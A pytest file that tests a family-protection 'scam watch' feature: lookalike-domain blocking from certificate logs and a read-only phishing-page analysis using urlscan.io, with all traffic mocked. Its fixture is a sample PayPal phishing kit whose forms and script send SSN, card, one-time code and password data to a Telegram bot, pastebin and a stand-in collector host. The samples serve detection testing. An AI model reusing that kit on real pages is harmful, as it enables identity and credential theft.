"""Part 8B module E: Scam watch. Lookalike watch (crt.sh + spelling permutations -> Guardian DNS block, told once,
admin unblock) and the read-only safe-look report (urlscan.io unlisted result + DOM: what the page asks for, where it
sends it, brand vs domain, age, plain verdict, report link-outs). Every HTTP call goes to an injected fake transport;
an unexpected host fails the test. Nothing touches the network and nothing is ever sent to the suspicious site."""
import asyncio
import json
import time
from datetime import datetime, timezone
from types import SimpleNamespace
from urllib.parse import unquote

import httpx
import pytest

from features_harness import DAD, DEV, build
from guardian import heuristics
from guardian.guardian_features import api as fapi, scamwatch as sw, shield_tools as st
from guardian.guardian_features.checker import Checker

NOW = float(int(time.time()))
URLSCAN_KEY = "12345678-90ab-cdef-1234-567890abcdef"
UUID = "0e3f4c5d-1111-2222-3333-444455556666"
SCAM_URL = "https://paypa1-login.top/verify?session=abc#x"
SCAM_HOST = "paypa1-login.top"

KIT = """<!doctype html><html><head><title>PayPal: Confirm your identity</title>
<link rel="icon" href="/img/pp-favicon.ico"></head>
<body><img class="logo" src="/img/paypal-logo.svg" alt="PayPal"><h1>Confirm your account</h1>
<form id="f1" action="https://api.telegram.org/bot123:ABC/sendMessage" method="post">
 <label for="a1">Social Security Number</label><input id="a1" name="field_1" type="text">
 <label>Card number <input name="cardNumber" autocomplete="cc-number"></label>
 <div>Security code</div><input name="f3" type="text">
 <input name="otp_code" placeholder="6-digit code from your text">
 <input type="hidden" name="ssn_hidden"><input type="submit" value="Continue">
</form>
<form action="https://pastebin.com/api/api_post.php"><input type="password" name="pw"></form>
<form action="/login"><input name="email" type="email"><input name="dob" placeholder="MM/DD/YYYY"></form>
<form action="https://collector.example-bad.net/save"><span>Upload the front of your driver's license</span>
<input type="file" name="up1"></form>
<script>fetch("https://api.telegram.org/bot999/sendMessage", {method: "POST"})</script>
</body></html>"""


def iso(ts: float) -> str:
    return datetime.fromtimestamp(ts, timezone.utc).strftime("%Y-%m-%dT%H:%M:%S")


class FakeNet:
    """urlscan.io, RDAP, Wayback and crt.sh. Records every request; any other host is a test failure."""
    ALLOWED = {"urlscan.io", "rdap.org", "web.archive.org", "crt.sh"}

    def __init__(self):
        self.requests: list[httpx.Request] = []
        self.result_ready = False
        self.dom_ready = False
        self.crt: dict[str, list] = {}           # crt.sh q -> rows
        self.crt_fail = False
        self.registered_days = 3

    def seen(self, host):
        return [r for r in self.requests if r.url.host == host]

    def handler(self, request: httpx.Request) -> httpx.Response:
        self.requests.append(request)
        u, host = request.url, request.url.host
        assert host in self.ALLOWED, f"unexpected outbound host {host}"
        if host == "urlscan.io":
            assert request.headers.get("api-key") == URLSCAN_KEY
            if request.method == "POST":
                body = json.loads(request.content)
                assert body["visibility"] == "unlisted"
                return httpx.Response(200, json={"uuid": UUID, "visibility": "unlisted"})
            if u.path.startswith("/dom/"):
                return httpx.Response(200, text=KIT) if self.dom_ready else httpx.Response(404, text="not yet")
            if not self.result_ready:
                return httpx.Response(404, json={"message": "Scan is not finished yet"})
            return httpx.Response(200, json={"verdicts": {"overall": {"score": 100, "malicious": True,
                                                                      "categories": ["phishing"], "brands": ["PayPal"]}},
                                             "task": {"screenshotURL": f"https://urlscan.io/screenshots/{UUID}.png"},
                                             "page": {"domain": SCAM_HOST, "url": "https://paypa1-login.top/verify"}})
        if host == "rdap.org":
            return httpx.Response(200, json={
                "events": [{"eventAction": "registration", "eventDate": iso(NOW - self.registered_days * 86400) + "Z"}],
                "entities": [{"roles": ["registrar"], "vcardArray": ["vcard", [["version", {}, "text", "4.0"],
                                                                              ["fn", {}, "text", "Example Registrar, Inc."]]],
                              "entities": [{"roles": ["abuse"], "vcardArray": ["vcard", [["email", {}, "text",
                                                                                          "abuse@registrar.example"]]]}]}]})
        if host == "web.archive.org":
            return httpx.Response(200, text="[]")
        if host == "crt.sh":
            if self.crt_fail:
                return httpx.Response(502, text="busy")
            assert u.params.get("output") == "json"
            return httpx.Response(200, json=self.crt.get(u.params.get("q"), []))
        raise AssertionError(host)


class FakeDB:
    def __init__(self):
        self.overrides: dict[int, tuple] = {}
        self.deleted: list[int] = []
        self.allow: set[str] = set()
        self._n = 0

    def add_override(self, domain, action, device_id, ttl):
        self._n += 1
        self.overrides[self._n] = (domain, action, device_id, ttl)
        return self._n

    def delete_override(self, oid):
        self.deleted.append(oid)
        self.overrides.pop(oid, None)

    def override_for(self, candidates, device_id):
        return "allow" if any(c in self.allow for c in candidates) else None

    def blocked(self):
        return {d for d, a, _dev, _ttl in self.overrides.values() if a == "block"}


DIRECTORY = {"entries": [{"id": "paypal", "name": "PayPal", "site": "paypal.com", "aliases": ["paypal"]},
                         {"id": "ssa", "name": "Social Security Administration", "site": "ssa.gov",
                          "aliases": ["social security"]}]}


def make(tmp_path, key=True, checker=None, **extra):
    net, gdb, ledger = FakeNet(), FakeDB(), []
    deps = {"shield_env": {"URLSCAN_KEY": URLSCAN_KEY} if key else {},
            "shield_transport": httpx.MockTransport(net.handler), "shield_now": lambda: NOW,
            "settings": SimpleNamespace(data_dir=tmp_path), "shield_geo": None, "scamwatch_now": lambda: NOW,
            "scamwatch_pace": 0, "guardian_db": gdb, "scamwatch_directory": lambda: DIRECTORY,
            "identity_ledger": lambda **kw: ledger.append(kw)}
    if checker is not None:
        deps["checker"] = checker
    deps.update(extra)
    client, admin, store, sent, deps, results = build(tmp_path, st, sw, extra_deps=deps)
    return SimpleNamespace(client=client, admin=admin, store=store, sent=sent, deps=deps, sw=results[1], net=net,
                           gdb=gdb, ledger=ledger)


# ====================================================================== the DOM, rules only
def test_dom_asks_and_destinations():
    out = sw.analyze_dom(KIT, SCAM_HOST)
    assert out["asks"] == ["ssn", "id_photo", "otp", "card", "cvv", "password", "dob"]
    by = {(s["host"], s["kind"]): s["carries"] for s in out["sends_to"]}
    assert by[("api.telegram.org", "chat_bot")] == ["ssn", "otp", "card", "cvv"]
    assert by[("pastebin.com", "paste_site")] == ["password"]
    assert by[(SCAM_HOST, "same_site")] == ["dob"]
    assert by[("collector.example-bad.net", "other_domain")] == ["id_photo"]
    assert out["sends_to"][0]["kind"] == "chat_bot"                      # worst first


def test_field_classification_edges():
    c = sw.classify_field
    assert c({"type": "text", "name": "giftCardCode", "autocomplete": ""}) == "gift_card"
    assert c({"type": "password", "name": "ssn", "autocomplete": ""}) == "ssn"          # name wins over type
    assert c({"type": "text", "name": "x", "autocomplete": "one-time-code"}) == "otp"
    assert c({"type": "text", "name": "x", "autocomplete": "bday"}) == "dob"
    assert c({"type": "text", "name": "zip", "placeholder": "Zip code", "autocomplete": ""}) is None
    assert c({"type": "text", "name": "promo", "label": "Promo code", "autocomplete": ""}) is None
    assert c({"type": "file", "name": "attachment", "autocomplete": "", "accept": ""}) is None
    assert c({"type": "file", "name": "f", "autocomplete": "", "accept": "image/*"}) == "id_photo"
    # "security code" is a CVV next to a card number, otherwise a one-time code
    alone = sw.analyze_dom('<form action="/x"><label>Security code <input name="c"></label></form>', "a.example")
    assert alone["asks"] == ["otp"]
    # a site action relative or on the same registered domain is the same site; a chat bot in a script counts
    page = sw.analyze_dom('<form action="https://login.example.com/p"><input type="password" name="p"></form>'
                          '<script>x("https://discord.com/api/webhooks/1/2")</script>', "www.example.com")
    assert {(s["host"], s["kind"]) for s in page["sends_to"]} == {("login.example.com", "same_site"),
                                                                  ("discord.com", "chat_bot")}


def test_brand_on_a_shop_badge_is_not_a_claim():
    shop = ('<html><head><title>Bob\'s Garden Supply</title></head><body><img alt="PayPal" src="/paypal-badge.png">'
            '<img alt="Sign in with Google" src="/g.png"><form action="/pay"><input autocomplete="cc-number" name="n">'
            '</form></body></html>')
    parsed = sw.analyze_dom(shop, "bobsgarden.example")
    res = sw.assess("https://bobsgarden.example/", "bobsgarden.example", parsed, {}, 4000, deps={})
    assert res["brand_vs_domain"] is None
    assert res["level"] == "looks_ok"
    assert res["verdict"] == "This page asks for your card number."


def test_permutations_never_contain_the_real_name():
    ps = sw.permutations("paypal.com")
    assert ps and all("paypal" not in p for p in ps)
    assert "paypl.com" in ps and "paypa1.com" in ps and "pay-pal.com" in ps
    gov = sw.permutations("medicare.gov")
    assert gov and not any(p.endswith(".gov") for p in gov)                # .gov can't be registered: other endings
    assert sw.permutations("irs.gov") == []                                # too short to permute safely


# ====================================================================== safe-look report
def test_report_flow_read_only(tmp_path):
    h = make(tmp_path)
    r = h.client.post("/api/f/scamwatch/report", json={"url": SCAM_URL}, headers=DEV)
    assert r.status_code == 202, r.text
    rep = r.json()
    rid = rep["id"]
    assert rep["status"] == "pending" and rep["host"] == SCAM_HOST
    assert rep["url"] == "https://paypa1-login.top/verify"                # query and fragment never leave Guardian
    assert rep["poll"] == f"/api/f/scamwatch/report/{rid}"
    # only the asker can see it
    assert h.client.get(f"/api/f/scamwatch/report/{rid}", headers=DAD).status_code == 404
    assert h.client.get(f"/api/f/scamwatch/report/{rid}").status_code == 401
    assert h.client.get(f"/api/f/scamwatch/report/{rid}", headers=DEV).json()["status"] == "pending"
    h.net.result_ready = True                                             # result ready, DOM not yet
    assert h.client.get(f"/api/f/scamwatch/report/{rid}", headers=DEV).json()["status"] == "pending"
    h.net.dom_ready = True
    done = h.client.get(f"/api/f/scamwatch/report/{rid}", headers=DEV).json()
    assert done["status"] == "done" and done["scanned"] is True
    assert [a["kind"] for a in done["asks"]] == ["ssn", "id_photo", "otp", "card", "cvv", "password", "dob"]
    assert {"host": "api.telegram.org", "kind": "chat_bot"}.items() <= done["sends_to"][0].items()
    bvd = done["brand_vs_domain"]
    assert (bvd["brand"], bvd["page_domain"], bvd["matches"], bvd["seen_in"]) == ("PayPal", SCAM_HOST, False, "scan")
    assert "paypal.com" in bvd["official_sites"]
    assert done["age_days"] == 3 and done["age_source"] == "registration"
    assert done["level"] == "scam_likely" and done["score"] == 100
    assert done["verdict"].startswith("This page asks for your Social Security number, photo of your ID, one-time "
                                      "code and other private details and sends it to a chat-app robot")
    assert "chat-app robot" in done["verdict"] and "isn't PayPal's real website" in done["verdict"]
    assert "category" not in done
    kinds = {l["kind"]: l for l in done["report_links"]}
    assert set(kinds) == {"google_safe_browsing", "netcraft", "registrar"}
    assert unquote(kinds["google_safe_browsing"]["url"]).endswith("url=https://paypa1-login.top/verify")
    assert kinds["registrar"]["url"].startswith("mailto:abuse@registrar.example?subject=")
    assert "Example Registrar" in kinds["registrar"]["label"]
    # read-only: nothing went to the page, nothing but the urlscan submit was a POST, no form was ever submitted
    assert not [q for q in h.net.requests if q.url.host in (SCAM_HOST, "api.telegram.org", "pastebin.com",
                                                             "collector.example-bad.net")]
    posts = [q for q in h.net.requests if q.method != "GET"]
    assert len(posts) == 1 and str(posts[0].url) == st.URLSCAN_SUBMIT
    assert json.loads(posts[0].content) == {"url": "https://paypa1-login.top/verify", "visibility": "unlisted"}
    assert [q.url.path for q in h.net.seen("urlscan.io") if q.url.path.startswith("/dom/")][-1] == f"/dom/{UUID}/"
    # the ledger has the start and the result
    acts = [(e["action"], e["status"]) for e in h.ledger if e["action"] == "scam_report"]
    assert acts == [("scam_report", "started"), ("scam_report", "scam_likely")]
    assert all(e["member"] == "moms-phone" for e in h.ledger if e["action"] == "scam_report")
    # polling a finished report doesn't call urlscan again
    n = len(h.net.requests)
    assert h.client.get(f"/api/f/scamwatch/report/{rid}", headers=DEV).json()["status"] == "done"
    assert len(h.net.requests) == n
    # a second family member asking about the same link reuses the household's fresh report (no new scan)
    again = h.client.post("/api/f/scamwatch/report", json={"url": SCAM_URL}, headers=DAD)
    assert again.status_code == 200 and again.json()["level"] == "scam_likely" and again.json()["id"] != rid
    assert len([q for q in h.net.requests if q.method == "POST"]) == 1


def test_report_survives_restart_of_scan_memory(tmp_path):
    h = make(tmp_path)
    rid = h.client.post("/api/f/scamwatch/report", json={"url": SCAM_URL}, headers=DEV).json()["id"]
    h.deps["shield"]._scans.clear()                                        # as if Guardian restarted
    h.net.result_ready = h.net.dom_ready = True
    assert h.client.get(f"/api/f/scamwatch/report/{rid}", headers=DEV).json()["status"] == "done"


def test_report_gives_up_without_dom(tmp_path):
    h = make(tmp_path)
    rid = h.client.post("/api/f/scamwatch/report", json={"url": SCAM_URL}, headers=DEV).json()["id"]
    h.net.result_ready = True
    for _ in range(sw.DOM_TRIES - 1):
        assert h.client.get(f"/api/f/scamwatch/report/{rid}", headers=DEV).json()["status"] == "pending"
    done = h.client.get(f"/api/f/scamwatch/report/{rid}", headers=DEV).json()
    assert done["status"] == "done" and done["scanned"] is False and done["asks"] == []
    assert done["level"] in ("caution", "scam_likely") and "note" in done          # urlscan said malicious + new


def test_official_site_needs_no_scan(tmp_path):
    h = make(tmp_path)
    r = h.client.post("/api/f/scamwatch/report", json={"url": "https://www.paypal.com/signin"}, headers=DEV)
    assert r.status_code == 200
    j = r.json()
    assert j["official"] is True and j["verdict"] == "This is PayPal's real website." and j["level"] == "looks_ok"
    assert h.net.requests == []
    # user-content pages on an official domain are never "the real site"
    assert h.sw.official_name("docs.google.com") is None and h.sw.official_name("ssa.gov") == "Social Security Administration"


def test_report_without_urlscan_key_checks_the_address_only(tmp_path):
    h = make(tmp_path, key=False)
    r = h.client.post("/api/f/scamwatch/report", json={"url": "http://paypal-secure-login.top/x"}, headers=DEV)
    assert r.status_code == 200, r.text
    j = r.json()
    assert j["status"] == "done" and j["scanned"] is False and j["asks"] == []
    assert "urlscan.io key" in j["note"]
    assert j["age_days"] == 3 and j["level"] in ("caution", "scam_likely")
    assert not h.net.seen("urlscan.io") and not h.net.seen("paypal-secure-login.top")


def test_report_rejects_private_links_and_limits(tmp_path, monkeypatch):
    h = make(tmp_path)
    assert h.client.post("/api/f/scamwatch/report", json={"url": "http://192.168.1.1/admin"}, headers=DEV).status_code == 400
    assert h.client.post("/api/f/scamwatch/report", json={"url": ""}, headers=DEV).status_code == 400
    assert h.client.post("/api/f/scamwatch/report", json={"url": SCAM_URL}).status_code == 401
    monkeypatch.setattr(sw, "REPORTS_PER_DAY", 1)
    assert h.client.post("/api/f/scamwatch/report", json={"url": SCAM_URL}, headers=DEV).status_code == 202
    assert h.client.post("/api/f/scamwatch/report", json={"url": "https://other-bad.top/"}, headers=DEV).status_code == 429


# ====================================================================== lookalike watch
def crt_row(name, days_ago, cid=1):
    t = NOW - days_ago * 86400
    return {"id": cid, "name_value": name, "common_name": name.split("\n")[0], "not_before": iso(t),
            "entry_timestamp": iso(t) + ".123"}


def test_a_cut_off_crtsh_answer_is_confirmed_before_blocking(tmp_path, monkeypatch):
    h = make(tmp_path, scamwatch_ct_per_run=4)
    h.admin.post("/api/admin/scamwatch/watch", json={"extra_domains": ["mycreditunion.org"]})
    filler = [crt_row(f"shop{i}.mycreditunion.org", 1, 100 + i) for i in range(20)]
    h.net.crt["%mycreditunion%"] = [crt_row("mycreditunion-login.xyz", 5, 1), crt_row("mycreditunion-portal.xyz", 5, 2),
                                    *filler]
    h.net.crt["mycreditunion-login.xyz"] = [crt_row("mycreditunion-login.xyz", 900, 3)]    # really years old
    h.net.crt["mycreditunion-portal.xyz"] = [crt_row("mycreditunion-portal.xyz", 5, 4)]    # really new
    monkeypatch.setattr(sw, "CT_MAX_BYTES", 2000)
    res = h.admin.post("/api/admin/scamwatch/run").json()
    assert res["new_blocks"] == ["mycreditunion-portal.xyz"]
    assert "mycreditunion-login.xyz" not in h.gdb.blocked()
    # no budget left to confirm: the name is only watched, never blocked
    h2 = make(tmp_path / "b", scamwatch_ct_per_run=1)
    h2.admin.post("/api/admin/scamwatch/watch", json={"extra_domains": ["mycreditunion.org"]})
    h2.net.crt["%mycreditunion%"] = h.net.crt["%mycreditunion%"]
    assert h2.admin.post("/api/admin/scamwatch/run").json()["new_blocks"] == []
    lst = h2.client.get("/api/f/scamwatch/lookalikes", headers=DEV).json()["lookalikes"]
    assert lst and all(x["status"] == "watching" for x in lst) and not h2.gdb.blocked()


def test_lookalike_watch_blocks_new_lookalikes_once(tmp_path):
    h = make(tmp_path, scamwatch_ct_per_run=6)
    assert h.admin.post("/api/admin/scamwatch/watch", json={"extra_domains": ["https://www.mycreditunion.org/login"]}).json()["household"] == ["mycreditunion.org"]
    h.net.crt["%mycreditunion%"] = [crt_row("mycreditunion-login.xyz\nwww.mycreditunion-login.xyz", 5, 1),
                                    crt_row("mycreditunion.org", 2, 2),                       # the real one
                                    crt_row("mycreditunionstore.com", 3, 3)]                  # no lure word: left alone
    h.net.crt["%paypal%"] = [crt_row("paypal-login-secure.top", 4, 10),
                             crt_row("www.paypal.com\npaypal.com", 1, 11),                   # official
                             crt_row("paypalobjects.com", 1, 12),
                             crt_row("paypal-help-desk.com", 900, 13), crt_row("paypal-help-desk.com", 2, 14),  # old
                             crt_row("paypal.irs-refund.gov", 1, 15),                         # .gov never blocked
                             crt_row("*.paypal-verify.pages.dev", 6, 16)]                     # shared host: the host
    first_perms = [p for p in sw.permutations("mycreditunion.org")][:3]
    h.net.crt[first_perms[2]] = [crt_row(first_perms[2], 10, 20)]
    h.net.crt[first_perms[0]] = [crt_row(first_perms[0], 400, 21)]                            # held for years
    res = h.admin.post("/api/admin/scamwatch/run").json()
    assert res["queries"] == 6 and res["failed"] == 0
    assert set(res["new_blocks"]) == {"mycreditunion-login.xyz", "paypal-login-secure.top", "paypal-verify.pages.dev",
                                      first_perms[2]}
    assert h.gdb.blocked() == set(res["new_blocks"])
    assert all(a == "block" and dev is None and ttl == sw.BLOCK_TTL_S for _d, a, dev, ttl in h.gdb.overrides.values())
    for d in heuristics.ALL_OFFICIAL | {"paypal.com", "mycreditunion.org"}:
        assert d not in h.gdb.blocked()
    assert len(h.sent) == 4 and all(s[1] == "lookalike_blocked" and s[3] is False for s in h.sent)
    assert any("look like paypal.com (paypal-login-secure.top)" in s[2] for s in h.sent)
    auto = [e for e in h.ledger if e["action"] == "lookalike_block"]
    assert len(auto) == 4 and all(e["actor"] == "ai" and e["status"] == "blocked" for e in auto)
    # the next run doesn't re-search fresh names, re-block or re-notify
    again = h.admin.post("/api/admin/scamwatch/run").json()
    assert again["new_blocks"] == [] and len(h.sent) == 4
    # the list (device or admin), then the admin unblocks one
    lst = h.client.get("/api/f/scamwatch/lookalikes", headers=DEV).json()
    assert {x["domain"] for x in lst["lookalikes"]} == set(res["new_blocks"])
    assert lst["watching"]["household"] == ["mycreditunion.org"] and lst["last_run"] == int(NOW)
    assert h.admin.get("/api/f/scamwatch/lookalikes").status_code == 200
    assert h.client.get("/api/f/scamwatch/lookalikes").status_code == 401
    assert h.client.post("/api/admin/scamwatch/lookalikes/paypal-login-secure.top/unblock").status_code == 401
    u = h.admin.post("/api/admin/scamwatch/lookalikes/paypal-login-secure.top/unblock")
    assert u.json() == {"domain": "paypal-login-secure.top", "status": "unblocked"}
    assert "paypal-login-secure.top" not in h.gdb.blocked() and h.gdb.deleted
    assert h.admin.post("/api/admin/scamwatch/lookalikes/never-seen.top/unblock").status_code == 404
    assert any(e["action"] == "lookalike_unblock" for e in h.ledger)
    # family summary: counts only
    s = sw.summary(h.store, "home")
    assert s["lookalikes_blocked"] == 3 and s["lookalikes_unblocked"] == 1 and s["household_sites_watched"] == 1
    assert all(isinstance(v, int) for v in s.values())


def test_lookalike_respects_admin_allow_and_crtsh_outage(tmp_path):
    h = make(tmp_path, scamwatch_ct_per_run=10)
    h.net.crt_fail = True
    res = asyncio.run(h.sw.run())
    assert res["failed"] == sw.CT_FAILS_STOP and res["queries"] == sw.CT_FAILS_STOP and res["new_blocks"] == []
    assert h.store.q("SELECT COUNT(*) n FROM scamwatch_ct")[0]["n"] == 0          # failures are retried next time
    h.net.crt_fail = False
    h.gdb.allow.add("paypal-login-secure.top")
    h.net.crt["%paypal%"] = [crt_row("paypal-login-secure.top", 4)]
    assert asyncio.run(h.sw.run())["new_blocks"] == []


def test_watch_list_validation(tmp_path):
    h = make(tmp_path)
    assert h.client.post("/api/admin/scamwatch/watch", json={"extra_domains": ["a.com"]}).status_code == 401
    assert h.admin.post("/api/admin/scamwatch/watch", json={"extra_domains": "a.com"}).status_code == 400
    r = h.admin.post("/api/admin/scamwatch/watch", json={"extra_domains": ["shop.example.com", "localhost", "router.lan",
                                                                           "notadomain"]}).json()
    assert r["household"] == ["example.com"] and len(r["refused"]) == 3
    r = h.admin.post("/api/admin/scamwatch/watch", json={"extra_domains": ["myschool.org"], "replace": True}).json()
    assert r["household"] == ["myschool.org"]
    assert h.sw.protected("myschool.org") and h.sw.protected("ssa.gov") and h.sw.protected("paypal.de")
    assert not h.sw.protected("paypa1.com")


# ====================================================================== link checker signal (raise-only)
def test_link_signal_raises_for_blocked_lookalike_and_risky_report(tmp_path):
    chk = Checker(None)
    h = make(tmp_path, checker=chk, scamwatch_ct_per_run=2)
    assert h.sw.link_signal in chk.link_signals
    h.net.crt["%mycreditunion%"] = [crt_row("mycreditunion-login.xyz", 5)]
    h.admin.post("/api/admin/scamwatch/watch", json={"extra_domains": ["mycreditunion.org"]})
    asyncio.run(h.sw.run())
    v = asyncio.run(chk.check("https://mycreditunion-login.xyz/start", "url"))
    assert v["score"] >= sw.SIGNAL_CAP and any("fake copy of mycreditunion.org" in x for x in v["reasons"])
    assert v["scamwatch"] == {"lookalike_of": "mycreditunion.org"}
    # nothing known: no signal; official: never
    assert asyncio.run(h.sw.link_signal("https://unknown-site.example/")) is None
    assert asyncio.run(h.sw.link_signal("https://www.paypal.com/")) is None
    # a finished risky report raises the same host for the household
    rid = h.client.post("/api/f/scamwatch/report", json={"url": SCAM_URL}, headers=DEV).json()["id"]
    h.net.result_ready = h.net.dom_ready = True
    h.client.get(f"/api/f/scamwatch/report/{rid}", headers=DEV)
    s = asyncio.run(h.sw.link_signal("http://paypa1-login.top/other"))
    assert s["score"] == sw.SIGNAL_CAP and s["category"] == "credential_harvest" and s["score"] > 0
    assert s["reasons"][0].startswith("A safe look at this page found: This page asks for your Social Security number")


# ====================================================================== worker + wiring
def test_worker_start_stop_and_daily_schedule(tmp_path, monkeypatch):
    h = make(tmp_path)
    calls = []

    async def fake_run(now=None):
        calls.append(1)
        h.store.x("INSERT INTO scamwatch_state(k,v) VALUES('last_run',?) ON CONFLICT(k) DO UPDATE SET v=excluded.v",
                  (str(int(NOW)),))
        return {}

    real_sleep = asyncio.sleep

    async def quick_sleep(s):
        await real_sleep(0)

    monkeypatch.setattr(h.sw, "run", fake_run)
    monkeypatch.setattr(sw.asyncio, "sleep", quick_sleep)

    async def go():
        h.sw.start()
        h.sw.start()                                                        # idempotent
        for _ in range(20):
            await real_sleep(0)
        await h.sw.stop()
        await h.sw.stop()

    asyncio.run(go())
    assert calls == [1]                                                      # ran once, then waits a day
    assert h.sw.lookalikes()["next_run"] == int(NOW) + sw.RUN_EVERY_S


def test_area_modules_order():
    mods = fapi.AREA_MODULES
    assert mods.index("shield_tools") < mods.index("scamwatch") < mods.index("assurance")
    assert mods.index("identity") < mods.index("scamwatch")


def test_mounted_through_mount_features(tmp_path):
    from fastapi import FastAPI, Header, HTTPException, Request
    from fastapi.testclient import TestClient

    def require_auth(request: Request) -> None:
        if request.cookies.get("sess") != "ok":
            raise HTTPException(401, "Sign in")

    def device_auth(authorization: str = Header(default="")) -> str:
        if not authorization.startswith("Bearer "):
            raise HTTPException(401, "Not linked")
        return authorization[7:]

    app = FastAPI()
    f = fapi.mount_features(app, require_auth=require_auth, device_auth=device_auth, db_path=tmp_path / "w.db",
                            extra_deps={"shield_env": {}, "settings": SimpleNamespace(data_dir=tmp_path),
                                        "shield_geo": None})
    assert any(isinstance(w, sw.ScamWatch) for w in f.workers)
    c = TestClient(app, cookies={"sess": "ok"})
    fam = c.get("/api/f/family").json()
    assert fam["scamwatch"]["lookalikes_blocked"] == 0
    assert any(getattr(s, "__self__", None).__class__ is sw.ScamWatch for s in f.checker.link_signals)
